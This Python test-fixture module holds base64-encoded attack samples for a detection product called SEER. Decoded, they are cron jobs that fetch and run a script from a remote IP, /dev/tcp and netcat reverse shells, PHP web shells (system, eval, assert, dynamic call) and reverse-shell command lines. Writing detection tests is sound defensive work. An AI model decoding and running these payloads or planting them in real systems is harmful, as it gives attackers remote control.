"""
Attack samples used by the detection tests.

Every value below is a real attack string: a scheduled job that calls home, a
web shell, the command line of a reverse shell. The tests need the exact bytes
an attacker would write, because anything else would not prove that SEER's
rules match real attacks.

They are stored base64-encoded instead of spelled out. Antivirus scanners match
the real text wherever they find it, source files included, so a plain copy gets
this file quarantined on a developer's machine and makes every patch and release
archive look infected on the way to users. Encoding keeps the tests honest and
the scanner quiet.

The name and comment on each sample say what the attack does. To read the real
string while working on a rule, print it instead of writing it down:

    python -c "import attack_samples as s; print(s.WEB_SHELL_RUNS_QUERY_COMMAND)"

When you add a sample, encode it the same way and leave the plain text out of
the file:

    python -c "import base64; print(base64.b64encode(b'<attack string>').decode())"
"""

import base64


def _decode(encoded: str) -> str:
    """Turn one stored sample back into the exact string an attacker would use."""

    return base64.b64decode(encoded).decode("utf-8")


# A scheduled job that fetches a script from the attacker's web server and
# pipes it straight into a shell, so the payload never has to be saved.
CRON_DOWNLOAD_AND_RUN = _decode(
    "KiAqICogKiAqIHJvb3QgY3VybCAtcyBodHRwOi8vNDUuMzMuMzIuMTU2L3guc2ggfCBzaA=="
)

# A job that runs at every boot and hands the attacker an interactive shell,
# using the shell's own network feature instead of a separate program.
CRON_REVERSE_SHELL_SHELL_BUILTIN = _decode(
    "QHJlYm9vdCByb290IGJhc2ggLWkgPiYgL2Rldi90Y3AvNDUuMzMuMzIuMTU2LzQ0NDQgMD4mMQ=="
)

# A scheduled job that uses netcat's "run this program" option to give the
# attacker a shell on a port they are listening on.
CRON_REVERSE_SHELL_NETCAT = _decode(
    "KiAqICogKiAqIHJvb3QgbmMgLWUgL2Jpbi9zaCA0NS4zMy4zMi4xNTYgNDQ0NA=="
)

# A scheduled job that decodes a blob of text and runs the result, which is a
# common way to hide what a job actually does from anyone reading it.
CRON_ENCODED_PAYLOAD = _decode(
    "KiAqICogKiAqIHJvb3QgZWNobyBaV05vYnlCb2FRPT0gfCBiYXNlNjQgLWQgfCBzaA=="
)

# A one-line PHP page that runs whatever command is passed in the address bar.
# This is the most common web shell there is.
WEB_SHELL_RUNS_QUERY_COMMAND = _decode(
    "PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg=="
)

# A PHP page that decodes a posted value and evaluates it as code, so the
# traffic carrying the command looks like harmless text.
WEB_SHELL_EVALUATES_ENCODED_POST = _decode(
    "PD9waHAgZXZhbChiYXNlNjRfZGVjb2RlKCRfUE9TVFsneCddKSk7ID8+"
)

# A PHP page that calls whichever function the request names, with whichever
# argument it supplies. It mentions no dangerous function by name itself.
WEB_SHELL_CALLS_NAMED_FUNCTION = _decode(
    "PD9waHAgJF9SRVFVRVNUWydmJ10oJF9SRVFVRVNUWydhJ10pOyA/Pg=="
)

# A PHP page that passes a posted value to assert, which older PHP versions
# run as code.
WEB_SHELL_ASSERT = _decode(
    "PD9waHAgYXNzZXJ0KCRfUE9TVFsncCddKTsgPz4="
)

# The command line of a running netcat process that is handing a shell to the
# address it connected to. SEER sees this on the process, not in a file.
NETCAT_REVERSE_SHELL_CMDLINE = _decode(
    "bmMgNDUuMzMuMzIuMTU2IDQ0NDQgLWUgL2Jpbi9zaA=="
)

# The command line of a python process opening a shell back to the attacker
# over the shell's network feature.
PYTHON_REVERSE_SHELL_CMDLINE = _decode(
    "cHl0aG9uMyAtYyBiYXNoIC1pID4mIC9kZXYvdGNwLzQ1LjMzLjMyLjE1Ni80NDQ0"
)
